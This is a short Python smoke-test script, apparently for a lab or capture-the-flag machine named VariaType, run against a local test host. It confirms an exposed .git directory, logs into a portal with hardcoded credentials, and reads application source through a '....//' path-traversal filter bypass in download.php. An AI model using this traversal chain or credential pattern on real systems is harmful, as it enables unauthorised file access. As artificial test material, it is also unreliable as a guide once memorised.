import http.cookiejar
import os
import urllib.parse
import urllib.request

BASE = os.environ.get("VARIATYPE_BASE", "http://127.0.0.1:18080")
jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

def request(host, path, data=None):
    headers = {"Host": host}
    payload = None if data is None else urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(BASE + path, data=payload, headers=headers)
    return opener.open(req, timeout=10).read()

for path in ("/", "/services", "/tools/variable-font-generator"):
    body = request("variatype.test", path)
    assert len(body) > 200, path

portal = request("portal.variatype.test", "/")
assert b"Internal Validation Portal" in portal
head = request("portal.variatype.test", "/.git/HEAD")
assert b"ref: refs/heads/master" in head
ref = request("portal.variatype.test", "/.git/refs/heads/master")
assert len(ref.strip()) == 40

request("portal.variatype.test", "/", {"username": "gitbot", "password": "G1tB0t_Acc3ss_2025!"})
dashboard = request("portal.variatype.test", "/dashboard.php")
assert b"Welcome" in dashboard and b"gitbot" in dashboard
files_page = request("portal.variatype.test", "/files.php")
assert b"Project deliveries" in files_page

traversal = "....//....//....//....//....//opt/variatype/app.py"
source = request("portal.variatype.test", "/download.php?" + urllib.parse.urlencode({"f": traversal}))
assert b"subprocess.run" in source and b"fonttools" in source

print("VariaType ordinary web and portal smoke: PASS")
